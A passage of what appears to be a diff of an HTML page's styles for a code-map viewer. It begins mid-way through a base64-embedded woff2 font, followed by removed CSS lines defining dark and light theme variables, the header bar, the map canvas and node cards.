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) format("woff2")}</style>
-<style>
-:root {
-  --sans: "Inter", ui-sans-serif, system-ui, -apple-system, "Segoe UI", sans-serif;
-  --mono: "JetBrains Mono", ui-monospace, "Cascadia Code", "SF Mono", Consolas, monospace;
-  --bg: #0f0f0f; --bg-rgb: 15, 15, 15; --grid: #1f1f1f;
-  --ink: 255, 255, 255; /* the colour the page tints with: white on dark, black on light */
-  --surface: #191919; --surface-hover: #1e1e1e; --raise: #232323; --raise-2: #2b2b2b;
-  --elev: rgba(26, 26, 26, .86); --hair: rgba(var(--ink), .06); --hair-2: rgba(var(--ink), .1);
-  --text: #ececec; --text-2: #b4b4b4; --text-3: #8b8b8b; --text-4: #5c5c5c;
-  --recent: #4ade80; --on-recent-text: #0b1f12;
-  --on: #ececec; --on-hover: #fff; --on-text: #0f0f0f; /* solid buttons, badges and dots */
-  --on-sev-text: #0f0f0f; /* text on a red or amber chip */
-  --ok: #6fd7a8; --sev-high: #f28b8b; --sev-medium: #f0c36b; --sev-low: #8b8b8b;
-  --warn-bg: rgba(240, 195, 107, .08); --warn-text: #f3d79b; --warn-sheet: rgba(46, 38, 18, .9);
-  --ok-bg: rgba(111, 215, 168, .08); --ok-text: #a9e5c9; --err-text: #f6a5a5;
-  --dir-bg: rgba(25, 25, 25, .7); --menu-solid: rgba(26, 26, 26, .94); --well: rgba(0, 0, 0, .3);
-  --palette-bg: rgba(30, 30, 30, .96); --modal-bg: rgba(30, 30, 30, .97);
-  --scrim: rgba(0, 0, 0, .45); --scrim-2: rgba(0, 0, 0, .5);
-  --shadow-lift: 0 18px 40px -20px rgba(0, 0, 0, 1);
-  --shadow-deep: 0 24px 64px -24px rgba(0, 0, 0, .9);
-  --ring: rgba(var(--ink), .88); --focus: rgba(var(--ink), .16);
-  --r-card: 20px; --r-panel: 24px; --r-ctl: 12px;
-  --ease: cubic-bezier(.16, 1, .3, 1); --ease-io: cubic-bezier(.65, 0, .35, 1);
-  --shadow-card: 0 1px 0 rgba(var(--ink), .035) inset, 0 12px 32px -20px rgba(0, 0, 0, .95);
-  --shadow-float: 0 0 0 1px rgba(var(--ink), .05), 0 24px 64px -24px rgba(0, 0, 0, .9);
-  --k-import: #6e6e6e; --k-http: #7aa7ff; --k-call: #b49cff; --k-rpc: #8f9bff; --k-event: #f19ac7; --k-queue: #f0c36b; --k-data: #63d2b8; --k-config: #6b7280; --k-contains: #4a4a4a;
-  --n-ui: #7cc4ff; --n-service: #b49cff; --n-worker: #f0c36b; --n-library: #6fd7a8; --n-feature: #8fb4ff; --n-data: #63d2b8; --n-config: #a3a3a3;
-  --n-test: #f19ac7; --n-script: #f5a66b; --n-infra: #f28b8b; --n-external: #e3a6f0; --n-misc: #8b8b8b; --n-dir: #a3a3a3; --n-file: #a3a3a3;
-  --n-module: #a3a3a3; --n-symbol: #c7b8ff; --n-route: #7aa7ff; --n-connector: #8b8b8b;
-  --m-GET: #6fd7a8; --m-POST: #7aa7ff; --m-PUT: #f0c36b; --m-PATCH: #c7a3ff; --m-DELETE: #f28b8b; --m-CALL: #6fcfd9; --m-ANY: #a3a3a3;
-  --panel-w: 360px; --pw: calc(var(--panel-w) + 32px); --gutter: 28px;
-  color-scheme: dark;
-}
-/* ---------- light theme: same variables, new values. Chosen by the Theme button (see ui/05-theme.js) ---------- */
-:root[data-theme="light"] {
-  color-scheme: light;
-  --bg: #f3f3f1; --bg-rgb: 243, 243, 241; --grid: #d2d2ce; --ink: 0, 0, 0;
-  --surface: #ffffff; --surface-hover: #fbfbfa; --raise: #ebebe8; --raise-2: #e0e0dc;
-  --elev: rgba(255, 255, 255, .92); --hair: rgba(0, 0, 0, .09); --hair-2: rgba(0, 0, 0, .15);
-  --text: #161616; --text-2: #3f3f3f; --text-3: #595959; --text-4: #666666;
-  --recent: #157a3a; --on-recent-text: #fff;
-  --on: #161616; --on-hover: #000; --on-text: #fff; --on-sev-text: #fff;
-  --ok: #1a8a5b; --sev-high: #c94a4a; --sev-medium: #946000; --sev-low: #666666;
-  --warn-bg: rgba(217, 160, 40, .16); --warn-text: #6b4500; --warn-sheet: rgba(255, 244, 214, .97);
-  --ok-bg: rgba(26, 138, 91, .12); --ok-text: #14603f; --err-text: #b42323;
-  --dir-bg: rgba(255, 255, 255, .7); --menu-solid: rgba(255, 255, 255, .96); --well: rgba(0, 0, 0, .06);
-  --palette-bg: rgba(255, 255, 255, .98); --modal-bg: rgba(255, 255, 255, .98);
-  --scrim: rgba(20, 20, 20, .32); --scrim-2: rgba(20, 20, 20, .38);
-  --ring: rgba(0, 0, 0, .85); --focus: rgba(0, 0, 0, .14);
-  --shadow-card: 0 0 0 1px rgba(0, 0, 0, .1), 0 1px 2px rgba(0, 0, 0, .06), 0 12px 28px -18px rgba(0, 0, 0, .3);
-  --shadow-float: 0 0 0 1px rgba(0, 0, 0, .1), 0 20px 48px -22px rgba(0, 0, 0, .4);
-  --shadow-lift: 0 16px 32px -18px rgba(0, 0, 0, .4);
-  --shadow-deep: 0 20px 48px -22px rgba(0, 0, 0, .4);
-  --k-import: #50555c; --k-http: #1f5fd6; --k-call: #6a45d6; --k-rpc: #4450cf; --k-event: #c43a85; --k-queue: #a8710c; --k-data: #0b7f6b; --k-config: #4f5661; --k-contains: #8d8d8d;
-  --n-ui: #1f7ac4; --n-service: #7a5ad8; --n-worker: #a8710c; --n-library: #1a8a5b; --n-feature: #3b6fd1; --n-data: #0f8a76; --n-config: #666666;
-  --n-test: #c43c86; --n-script: #c06a1d; --n-infra: #c94a4a; --n-external: #a24dbb; --n-misc: #666666; --n-dir: #666666; --n-file: #666666;
-  --n-module: #666666; --n-symbol: #6a55c4; --n-route: #2f6fe0; --n-connector: #666666;
-  --m-GET: #1a8a5b; --m-POST: #2f6fe0; --m-PUT: #a8710c; --m-PATCH: #7a4fd0; --m-DELETE: #c94a4a; --m-CALL: #0d7f8c; --m-ANY: #666666;
-}
-:root[data-theme="light"] .mark { filter: invert(1); } /* the logo image is white, so it is inverted to black */
-:root[data-theme="light"] #search::placeholder { color: var(--text-3); } /* the browser's default grey is too faint on white */
-html.theme-switching *, html.theme-switching *::before, html.theme-switching *::after { transition: none !important; } /* a change of theme is instant, never animated */
-body.no-panel { --pw: 0px; }
-* { box-sizing: border-box; }
-html, body { margin: 0; height: 100%; background: var(--bg); color: var(--text); font-family: var(--sans); font-size: 13.5px; overflow: hidden; -webkit-font-smoothing: antialiased; }
-button, input { font: inherit; color: inherit; }
-button { -webkit-tap-highlight-color: transparent; }
-::selection { background: rgba(var(--ink), .2); }
-svg.i { width: 16px; height: 16px; fill: none; stroke: currentColor; stroke-width: 1.75; stroke-linecap: round; stroke-linejoin: round; flex: none; }
-.glass { background: var(--elev); backdrop-filter: blur(20px) saturate(1.2); -webkit-backdrop-filter: blur(20px) saturate(1.2); box-shadow: var(--shadow-float); }
-.kbd { font-family: var(--mono); font-size: 10.5px; color: var(--text-3); background: rgba(var(--ink), .06); border-radius: 6px; padding: 1px 6px; line-height: 17px; }
-
-/* ---------- top bar: brand + path left, search centered, actions right ---------- */
-header { position: fixed; inset: 0 0 auto 0; height: 64px; display: grid; grid-template-columns: 1fr auto 1fr; align-items: center; gap: 12px; padding: 0 16px; z-index: 10; pointer-events: none;
-  background: linear-gradient(to bottom, rgba(var(--bg-rgb), .96) 35%, rgba(var(--bg-rgb), 0)); }
-header > * { pointer-events: auto; }
-.hl { display: flex; align-items: center; gap: 4px; min-width: 0; }
-.hc { display: flex; justify-content: center; }
-.hr { display: flex; align-items: center; justify-content: flex-end; gap: 4px; }
-.brand { display: flex; align-items: center; gap: 10px; font-weight: 600; letter-spacing: -.01em; white-space: nowrap; padding-right: 6px; }
-.mark { height: 22px; width: auto; display: block; flex: none; }
-#crumbs { display: flex; align-items: center; min-width: 0; overflow: hidden; }
-#crumbs .sep { color: var(--text-4); padding: 0 1px; }
-#crumbs button { background: none; border: 0; padding: 6px 10px; border-radius: 999px; cursor: pointer; color: var(--text-3); white-space: nowrap; max-width: 220px; overflow: hidden; text-overflow: ellipsis; transition: background .2s var(--ease), color .2s var(--ease); }
-#crumbs button:hover { background: rgba(var(--ink), .06); color: var(--text); }
-#crumbs button.cur { color: var(--text); }
-.btn { height: 36px; display: inline-flex; align-items: center; gap: 8px; padding: 0 14px; border-radius: 999px; border: 0; background: transparent; color: var(--text-2); cursor: pointer; white-space: nowrap; text-decoration: none; font-size: 13px;
-  transition: background .2s var(--ease), color .2s var(--ease), transform .2s var(--ease); }
-.btn:hover { background: rgba(var(--ink), .07); color: var(--text); }
-.btn:active { transform: scale(.97); }
-.btn.icon { width: 36px; padding: 0; justify-content: center; }
-.btn.soft { background: rgba(var(--ink), .06); color: var(--text); }
-.btn.soft:hover { background: rgba(var(--ink), .1); }
-.btn.primary { background: var(--on); color: var(--on-text); }
-.btn.primary:hover { background: var(--on-hover); }
-.btn:disabled { opacity: .35; cursor: default; }
-.btn .badge { min-width: 16px; height: 16px; border-radius: 999px; background: var(--on); color: var(--on-text); font-size: 10px; font-weight: 600; display: grid; place-items: center; padding: 0 4px; }
-#btn-up[hidden] { display: none; }
-#search-btn { width: min(460px, 36vw); height: 40px; justify-content: flex-start; gap: 10px; padding: 0 8px 0 16px; background: var(--raise); color: var(--text-3); }
-/* the Theme button adds 48px (44px and a gap) to the right side, so the search box gives up the same, and the project name and buttons fit as before. Under 701px the bar is the phone layout's job and is left as it was. */
-@media (min-width: 701px) { #search-btn { width: min(460px, max(calc(36vw - 48px), 250px)); } }
-#search-btn:hover { background: var(--raise-2); color: var(--text-2); }
-#search-btn .kbd { margin-left: auto; }
-.rel { position: relative; }
-
-/* ---------- canvas ---------- */
-#stage { position: fixed; inset: 0; overflow: hidden; background-color: var(--bg); background-image: radial-gradient(var(--grid) 1px, transparent 1px); background-size: 24px 24px; }
-#svg { width: 100%; height: 100%; display: block; cursor: grab; user-select: none; }
-#svg.panning { cursor: grabbing; }
-#svg { touch-action: none; } /* a finger drags the map instead of the browser taking the touch; only affects touch */
-@media (pointer: coarse) { html, body { overscroll-behavior: none; } } /* no bounce of the page under the map */
-#viewport { transform-origin: 0 0; }
-#viewport.anim { transition: transform .5s var(--ease), opacity .35s var(--ease); }
-#context { position: absolute; left: 24px; top: calc(var(--hh, 64px) + 8px); max-width: min(520px, calc(100% - var(--pw) - 64px)); pointer-events: none; transition: opacity .3s var(--ease); }
-/* the flow bar takes the heading's place while a flow plays */
-body.in-flow #context { opacity: 0; }
-#context .k { display: inline-flex; align-items: center; gap: 8px; font-size: 12.5px; color: var(--text-3); }
-#context .k .ico { width: 20px; height: 20px; border-radius: 7px; }
-#context::before { content: ""; position: absolute; inset: -28px -60px -28px -40px; background: radial-gradient(closest-side, rgba(var(--bg-rgb), .9), rgba(var(--bg-rgb), 0)); z-index: -1; }
-#context h1 { margin: 6px 0 4px; font-size: 24px; font-weight: 600; letter-spacing: -.025em; }
-#context p { margin: 0; color: var(--text-2); line-height: 1.55; font-size: 14px; }
-.ctx-more { display: none; } /* the More / Less toggle under the description is for phones */
-#ask-live { position: absolute; width: 1px; height: 1px; overflow: hidden; clip-path: inset(50%); white-space: nowrap; }
-
-/* ---------- cards ---------- */
-.node foreignObject { pointer-events: none; overflow: visible; }
-.node .card { pointer-events: auto; cursor: pointer; }
-.fo-pad { width: 100%; height: 100%; padding: var(--gutter); }
-.card { width: 100%; height: 100%; border-radius: var(--r-card); background: var(--surface); padding: 16px 18px; display: flex; flex-direction: column; gap: 7px; overflow: hidden; position: relative;
-  box-shadow: var(--shadow-card); transition: background .25s var(--ease), box-shadow .25s var(--ease), transform .3s var(--ease);
-  animation: cardIn .55s var(--ease) both; animation-delay: var(--d, 0ms); }
-@keyframes cardIn { from { opacity: 0; transform: translateY(8px) scale(.985); } }
-.card > * { flex-shrink: 0; }
-.node:hover .card { background: var(--surface-hover); transform: translateY(-2px); box-shadow: 0 1px 0 rgba(var(--ink), .05) inset, var(--shadow-lift); }
-/* selected: a soft ring that follows the card's radius, plus a faint halo */
-.node.sel .card { background: var(--surface-hover); box-shadow: 0 0 0 1.5px rgba(var(--ink), .5), 0 0 0 6px rgba(var(--ink), .05), var(--shadow-lift); }
-.node.sel .card.external { box-shadow: inset 0 0 0 1.5px rgba(var(--ink), .1), 0 0 0 1.5px rgba(var(--ink), .5), 0 0 0 6px rgba(var(--ink), .05); }
-.node.flash .card { animation: flash 1.2s var(--ease) 2; }
-@keyframes flash { 50% { box-shadow: 0 0 0 1.5px rgba(var(--ink), .6), 0 0 0 10px rgba(var(--ink), .08); } }
-.head { display: flex; align-items: center; gap: 10px; min-width: 0; }
-.ico { width: 30px; height: 30px; border-radius: 10px; display: grid; place-items: center; flex: none; color: var(--c); background: color-mix(in srgb, var(--c) 13%, transparent); }
-.ico svg { width: 15px; height: 15px; fill: none; stroke: currentColor; stroke-width: 2; stroke-linecap: round; stroke-linejoin: round; }
-.title { font-size: 15px; font-weight: 600; letter-spacing: -.015em; line-height: 1.3; overflow: hidden; min-width: 0; flex: 1; display: -webkit-box; -webkit-box-orient: vertical; -webkit-line-clamp: 2; overflow-wrap: anywhere; }
-.card > .title { flex: none; } /* an endpoint's name, on its own row under the method and path */
-/* footer: size on the left, recent-work pill on the right, pinned to the bottom of the card */
-.foot { margin-top: auto; display: flex; align-items: center; justify-content: space-between; gap: 8px; min-height: 23px; }
-.foot .meta { align-self: center; }
-svg.lod-low .foot .meta { visibility: hidden; }
-.title.mono { font-family: var(--mono); font-size: 13px; font-weight: 500; }
-.meta { font-size: 11.5px; color: var(--text-3); white-space: nowrap; font-variant-numeric: tabular-nums; background: rgba(var(--ink), .05); border-radius: 999px; padding: 2px 8px; }
-.desc { color: var(--text-2); font-size: 13px; line-height: 19px; display: -webkit-box; -webkit-box-orient: vertical; -webkit-line-clamp: var(--lines, 2); overflow: hidden; max-height: calc(var(--lines, 2) * 19px); }
-.desc[style*="--lines:1"] { -webkit-line-clamp: 1; } .desc[style*="--lines:2"] { -webkit-line-clamp: 2; } .desc[style*="--lines:3"] { -webkit-line-clamp: 3; }
-.desc.empty { color: var(--text-4); }
-.method { font-family: var(--mono); font-size: 10.5px; font-weight: 600; padding: 3px 8px; border-radius: 8px; color: var(--m); background: color-mix(in srgb, var(--m) 14%, transparent); letter-spacing: .02em; flex: none; }
-.rpath { font-family: var(--mono); font-size: 12px; color: var(--text-2); white-space: nowrap; overflow: hidden; text-overflow: ellipsis; min-width: 0; }
-.card.external { background: transparent; box-shadow: inset 0 0 0 1.5px rgba(var(--ink), .1); }
-.node:hover .card.external { background: rgba(var(--ink), .03); }
